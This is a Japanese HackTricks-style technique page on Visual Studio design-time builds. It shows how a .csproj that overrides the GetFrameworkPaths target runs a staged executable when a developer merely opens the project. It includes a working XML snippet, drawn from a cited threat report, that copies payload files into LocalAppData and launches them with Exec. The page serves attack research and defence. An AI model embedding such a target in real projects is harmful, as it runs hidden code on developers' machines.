# <span class="translation-source-anchor" id="visual-studio-project-design-time-msbuild-execution"></span>Visual Studio プロジェクトのデザイン時 MSBuild 実行

{{#include ../banners/hacktricks-training.md}}

Visual Studio で C# プロジェクトを開くことは、単に内容を読み込むだけではありません。デザイン時ビルドでは、開発者が Build または Run を選択する**前に**、IntelliSense、参照、デバッグを初期化するため、名前付きの MSBuild ターゲットが呼び出されます。`GetFrameworkPaths` はそのようなターゲットの1つです。これを再定義したプロジェクトは、別途ペイロードをクリックさせることなく、プロジェクトの読み込みをユーザーコンテキストでのコード実行に変えることができます。<sup>[[1]](#references)[[2]](#references)</sup>

報告されたプロジェクトでは、リソースファイルを宣言した後、置き換えたターゲット内で `MakeDir`、`Copy`、`Exec` を使用し、同じ場所に置かれたペイロードを配置して起動していました。この抜粋は、元の Figure 6 に示された実行経路を残したものです。これは単独の XML ファイルではなく、`.csproj` の中に記述します。<sup>[[1]](#references)</sup>

```xml
<ItemGroup>
  <ResourceFiles Include="Resources\**\*.*" />
</ItemGroup>
<Target Name="GetFrameworkPaths">
  <MakeDir Directories="$(LocalAppData)\Microsoft\RuntimeBrokers" />
  <Copy SourceFiles="@(ResourceFiles)"
        DestinationFolder="$(LocalAppData)\Microsoft\RuntimeBrokers\%(RecursiveDir)"
        SkipUnchangedFiles="true" />
  <Exec Command='start "" "$(LocalAppData)\Microsoft\RuntimeBrokers\RuntimeBroker.exe"' />
</Target>
```

**インポート順序が重要です:** MSBuild はターゲットの *最後の* 定義を使用します。プロジェクトファイルに記述したターゲットが、後続のインポートで再定義された場合に Microsoft のターゲットを置き換えるとは限りません。`<Project Sdk="...">` を使用する SDK スタイルのプロジェクトでは、プロジェクト本体の後に SDK ターゲットが暗黙的にインポートされるため、このオーバーライドがあらゆるプロジェクトで確実に機能すると想定せず、評価済みのインポート順序を確認してください。`MSBuild.exe -preprocess:expanded.xml project.csproj` はプロジェクトをビルドせずにインポートを展開するため、有効なターゲット定義を特定するのに役立ちます。<sup>[[3]](#references)[[4]](#references)</sup>

これは開発者プロジェクトの実行面であり、VSIX 拡張機能のインストールでも、それ自体で権限昇格を引き起こすものでもありません。ステージングされた実行可能ファイルが悪意のある隣接 `.exe.config` または DLL を使用している場合は、[AppDomainManager のハイジャックと DLL サイドローディング](../windows-hardening/windows-local-privilege-escalation/dll-hijacking/)に進んでください。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Unit 42 - Blinder Tunnel キャンペーン、イラクのインフラを標的に](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [2] [Microsoft Learn - Visual Studio との統合（MSBuild）](https://learn.microsoft.com/en-us/visualstudio/msbuild/visual-studio-integration-msbuild?view=visualstudio)
- [3] [Microsoft Learn - MSBuild ターゲット](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-targets)
- [4] [Microsoft Learn - MSBuild コマンドライン リファレンス](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-command-line-reference?view=visualstudio)

{{#include ../banners/hacktricks-training.md}}
